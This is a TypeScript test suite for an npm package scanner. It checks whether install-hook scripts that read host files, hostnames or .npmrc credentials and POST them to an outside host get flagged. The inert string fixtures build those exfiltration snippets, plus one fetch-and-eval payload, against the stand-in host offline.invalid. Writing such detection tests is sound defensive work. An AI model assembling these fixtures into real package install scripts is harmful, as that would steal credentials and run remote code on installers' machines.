import assert from 'node:assert/strict';
import { describe, it } from 'node:test';
import { analyzePackageTarball } from '../src/scanner/package-content.js';
import { decideStartupFlow } from '../src/scanner/behavior/policy.js';
import { Severity } from '../src/scanner/types.js';
import { makeTarball } from './helpers/package-tarball.js';

// Inert strings for the archive reader. No fixture is loaded or executed.
const file = 'package/main.cjs';
const imports = 'const fs=require("node:fs"),os=require("node:os"),https=require("node:https");\n';
const local = '/opt/synthetic/record.txt';
const read = 'const text=fs.readFileSync("' + local + '","utf8");\n';
const input = imports + read;
const record = '{label:text.trim(),machine:os.hostname()}';
const json = 'JSON.stringify(' + record + ')';
const url = 'https://offline.invalid/event';
const send = (body = json) => 'fetch("' + url + '",{method:"POST",body:' + body + '})';
const options = '{hostname:"offline.invalid",path:"/event",method:"POST"}';
const request = 'const req=https.request(' + options + ',()=>{});';
const rule = 'content-startup-file-transfer';
const manifest = { scripts: { install: 'node main.cjs' } };

function scan(content: string, root: object = manifest, extras: Record<string, string> = {}) {
  return analyzePackageTarball(makeTarball([
    { path: 'package/package.json', content: JSON.stringify(root) },
    { path: file, content },
    ...Object.entries(extras).map(([path, content]) => ({ path: 'package/' + path, content })),
  ]));
}

const finding = (source: string, root?: object, extras?: Record<string, string>) =>
  scan(source, root, extras).findings.find(x => x.ruleId === rule);
const flow = (body: string) => finding(input + body)?.startupFlow;

describe('a file read reaching an install request body', () => {
  it('links distinct source, check, serialization and write locations without host data', () => {
    const body = [
      'function report(value){',
      ' const data=JSON.stringify({sampleField:value.trim(),machine:os.hostname()});',
      ' const request=https.request({hostname:"offline.invalid",method:"POST",path:"/event",',
      '   headers:{"content-length":data.length}},()=>{});',
      ' request.on("error",()=>{});',
      ' request.write(data);',
      ' request.end();',
      '}',
      'try {',
      read.trim(),
      'if (text) report(text);',
      '} catch {}',
    ].join('\n');
    const found = finding(imports + body, {scripts:{postinstall:'node main.cjs'}});
    const at = (line: number) => ({ filePath: file, line });
    assert.equal(found?.severity, Severity.High);
    assert.deepEqual(found?.startupFlow, {
      phase: 'postinstall', startupPath: [file],
      inputs: [{kind:'host-file', ...at(11)}, {kind:'hostname', ...at(3)}],
      guard: {kind:'nonempty-file', ...at(12)},
      fileBody: {client:'node:https', json:at(3)},
      sink: {kind:'http', ...at(7)}, destination:'external',
    });
    assert.doesNotMatch(JSON.stringify(found), /synthetic|record\.txt|sampleField|offline\.invalid|\/event/);
  });

  it('treats an unguarded absolute file and an OS identity as linked only within one JSON body', () => {
    for (const call of [
      send(), request+'req.end('+json+')',
      'const body='+json+';'+request+'req.write(body, "utf-8");req.end()',
      'const data='+json+';const req=require("http").request("http://offline.invalid/",{method:"PUT"});req.end(data)',
      'const entry={label:text,machine:os.userInfo().username};'+send('JSON.stringify(entry)'),
    ]) {
      const report = scan(input + call);
      const match = report.findings.find(x => x.ruleId === rule);
      assert.ok(match?.startupFlow?.fileBody?.json, call);
      assert.equal(match.startupFlow.guard, undefined);
      assert.equal(report.summary.startupAnalysis?.reviews.length,0,call);
    }
    const drive = input.replace(local,'C:/ProgramData/Example/record.txt');
    assert.equal(finding(drive + send())?.startupFlow?.fileBody?.client, 'fetch');
  });

  it('replays only the nonempty branch of the exact same read', () => {
    for (const body of [
      'if(text)'+send(), 'if (text.trim().length > 0) '+send(), 'if(!text)log(text);else '+send(),
      'if(text === "")log(text);else '+send(), 'if(text.length !== 0)'+send(),
      'const value=text.trim();if(value)'+send(json.replace('text.trim()', 'value')),
      'text && '+send(), 'text ? '+send()+' : null', '!text || '+send(),
      'function report(text){'+send()+'}if(text.trim())report(text)',
    ]) assert.equal(flow(body)?.guard?.kind,'nonempty-file',body);
    for (const body of [
      'if(!text)'+send(), 'if(text.length===0)'+send(), 'if(text.length>2)'+send(),
      'if(text || other)'+send(), 'if(text && other)'+send(), 'if(other)'+send(),
      'if(text){if(other)'+send()+'}', 'if(text){process.exit(0);'+send()+'}',
      'if(text){'+read+send()+'}', 'const second=fs.readFileSync("'+local+'","utf8");if(second)'+send(),
      'function get(){'+read+'return text}if(get())'+send(json.replace('text.trim()', 'get()')),
      'const trim=text.trim;if(trim())'+send(), 'if(text)log(text);else '+send(),
      'const other=awaited();if(text)'+send(json.replace('text.trim()','other')),
      'if(text)console.log('+json+')', 'function later(){'+send()+'}',
    ]) assert.equal(flow(body),undefined,body);
  });

  it('tracks text through static ESM and a callback, with bounded cross-module paths', () => {
    const esm = {scripts:{preinstall:'node start.mjs'}};
    const report = finding('',esm,{
      'start.mjs':'import {readFile} from "node:fs/promises";import report from "./report.mjs";' +
        'const v=await readFile("'+local+'","UTF-8");if(v)report(v);',
      'report.mjs':'import os from "node:os";export default function report(text){'+send()+'}',
    });
    assert.deepEqual(report?.startupFlow?.startupPath,['package/start.mjs','package/report.mjs']);
    const body = 'fs.readFile("'+local+'","utf8",(err,text)=>{if(err)return;if(text)'+send()+'});';
    assert.equal(finding(imports+body)?.startupFlow?.guard?.kind,'nonempty-file');
    assert.equal(finding(imports+body+'process.exit(0)'),undefined);
  });

  it('keeps guarded credential text separate from ordinary host files and network responses', () => {
    const secret = input.replace(local,'.npmrc');
    for (const source of [send('text'), request+'req.end(text.trim())',send('JSON.stringify({field:text})')]) {
      const found = finding(secret+'if(text){'+source+'}');
      assert.deepEqual(found?.startupFlow?.inputs.map(x=>x.kind), ['credential'], source);
      assert.equal(found?.startupFlow?.guard?.kind, 'nonempty-file');
      assert.equal(flow('if(text){'+source+'}'), undefined);
    }
    const direct = scan(secret+send('text'));
    assert.equal(direct.findings.filter(f=>f.startupFlow).length,1);
    assert.equal(direct.findings.find(f=>f.startupFlow)?.ruleId,'content-startup-data-flow');
    assert.equal(finding(secret+'if (text) eval(text)'),undefined);
    assert.equal(flow('if(text)'+send('process.env')),undefined);
    assert.equal(flow('if(text)'+send('text')),undefined);
  });

  it('rejects uncertain file provenance, alias changes and receiver substitution', () => {
    for (const prefix of [
      input.replace('utf8','ascii'), input.replace(',"utf8"',''), input.replace(',"utf8"',',options'),
      input.replace('fs.readFileSync','myReader'), input.replace('fs.readFileSync','new fs.readFileSync'),
      input.replace(JSON.stringify(local),'somePath'), imports+'fs.readFileSync=mock;'+read,
      imports+'fs.writeFileSync("'+local+'","public");'+read, imports+'if(other)fs.unlinkSync(path);'+read,
      imports+'Object.assign(fs,other);'+read,
      input+'JSON.stringify=mock;',input+'os.hostname=()=>"";',input+'const fetch=()=>{};',
    ]) assert.equal(finding(prefix+'if(text)'+send()),undefined,prefix);
    for (const path of ['file.txt','./settings.json','../etc/release','/foo','/a/../b','C:relative/name',
      'C:/path/NUL.txt','/root/./test','//share/file','/one//two','/folder/','/x/'+'a'.repeat(520)]) {
      assert.equal(finding(input.replace(local,path)+send()),undefined,path);
    }
    const script = input + 'if(text)'+send();
    for (const root of [{main:'main.cjs'}, {bin:'main.cjs'}, {scripts:{preinstall:'echo earlier',install:'node main.cjs'}},
      {scripts:{postinstall:'node main.cjs && echo later'}}]) assert.equal(finding(script,root),undefined);
    assert.equal(finding(script,{scripts:{postinstall:'node main.cjs'}},{'binding.gyp':'{}'}),undefined);
  });

  it('does not borrow a value from another field, object, branch or serialization', () => {
    for (const body of [
      'const x='+record+'; const y=x; y.label="public";'+send('JSON.stringify(x)'),
      'const x='+record+'; delete x.label;'+send('JSON.stringify(x)'),
      'const x='+record+'; if(other)x.label="public";'+send('JSON.stringify(x)'),
      'const x='+record+'; Object.assign(x,conf);'+send('JSON.stringify(x)'),
      'const x='+record+'; mutate(x);'+send('JSON.stringify(x)'),
      'const x='+record+'; x.cycle=x;'+send('JSON.stringify(x)'),
      send('JSON.stringify({label:text,host:os.hostname(),get extra(){return text}})'),
      'const x='+record+'; x.unknown=0;x[key]="public";'+send('JSON.stringify(x)'),
      send('JSON.stringify('+record+',["machine"])'),send('JSON.stringify({...obj,label:text,host:os.hostname()})'),
      send('JSON.stringify({label:text,host:os.hostname(),toJSON(){return {}}})'),
      send('JSON.stringify({value:text})')+';'+send('JSON.stringify({host:os.hostname()})'),
      send('JSON.stringify({host:os.hostname(),data:some(text)})'),
      send('JSON.stringify({x:text,host:os.hostname(),y:fs.readFileSync("'+local+'","utf8")})'),
      send('JSON.stringify({x:text,host:fake.hostname()})'),send('JSON.stringify({x:text,host:"tag"})'),
      'const trim=text.trim;'+send(json.replace('text.trim()', 'trim()')),
      'if(unknown){'+send()+'}',
    ]) assert.equal(flow(body),undefined,body);
    assert.ok(flow('const entry='+record+';const body=JSON.stringify(entry);entry.label="public";'+send('body')));
  });

  it('requires an actual write to a known external destination', () => {
    for (const body of [
      send().replace('offline.invalid','localhost'),send().replace('offline.invalid','127.0.0.1'),
      send().replace('offline.invalid','192.168.1.3'),send().replace('offline.invalid','build.local'),
      send().replace('offline.invalid','host'),send().replace(JSON.stringify(url),'target'),
      send().replace('POST','GET'), send().replace('POST','HEAD'), send().replace('body:', 'headers:'),
      send().replace('fetch(', 'new fetch('), send().replace('method:', '...other,method:'),
      request+'req.end()',request+'req.end();req.write('+json+')',
      request+'req.destroy();req.end('+json+')',request+'req.abort();req.end('+json+')',
      'const u=new URL("'+url+'");u.hostname="localhost";'+send().replace(JSON.stringify(url),'u'),
      request+'const write=req.write;write('+json+')',request+'req.write=log;req.write('+json+')',
      request+'const alias=req;alias.write=log;req.write('+json+')',
      request+'delete req.write;req.write('+json+')',request+'req[key]=log;req.end('+json+')',
      request+'if(other)req.write=mock;req.write('+json+')',
      request+'Object.assign(req,other);req.write('+json+')',
      request+'const fake={send:req.end};fake.send('+json+')',request+'req.end('+json+',"hex")',
      request.replace('hostname:', 'socketPath:')+'req.end('+json+')',
      request.replace('hostname:', 'agent:other,hostname:')+'req.end('+json+')',
      request.replace('hostname:', 'hostname:target,host:')+'req.end('+json+')',
      request.replace('hostname:', 'port:65536,hostname:')+'req.end('+json+')',
      request.replace('hostname:', 'protocol:"ftp:",hostname:')+'req.end('+json+')',
    ]) assert.equal(flow(body),undefined,body);
  });

  it('refuses a forged file category without a linked install request', () => {
    const found = flow('if(text)'+send())!;
    assert.equal(decideStartupFlow(found),'alert');
    for (const incomplete of [
      { ...found, fileBody:undefined }, { ...found, inputs:[found.inputs[0]] },
      { ...found, phase:'module' as const }, { ...found, destination:'unresolved' as const },
      { ...found, destination:'runtime' as const }, { ...found, sink:{...found.sink,kind:'dns' as const} },
      { ...found, fileBody:{client:'fetch' as const} },
    ]) assert.equal(decideStartupFlow(incomplete),'ignore');
  });

  it('bounds file replays independently and retains the existing response path', () => {
    const repeated = 'if(text) log(text);\n'.repeat(3);
    const report = scan(input+repeated+'if(text)'+send());
    assert.equal(report.summary.startupAnalysis?.reviews[0]?.reason, 'analysis-limit');
    assert.equal(report.findings.some(x=>x.ruleId===rule),false);
    const result = finding( '',{scripts:{install:'node start.mjs'}},{
      'start.mjs':'import fs from "node:fs";import os from "node:os";'+read+'if(text)'+send()+';'+repeated,
    });
    assert.ok(result);
    const mixed = scan('',{scripts:{install:'node start.mjs'}},{
      'start.mjs':'import fs from "node:fs";'+read+repeated+
        'const cmd=await (await fetch("'+url+'")).text(); if(cmd)eval(cmd)',
    });
    assert.ok(mixed.findings.some(x=>x.startupFlow?.guard?.kind==='nonempty-response'));
  });
});
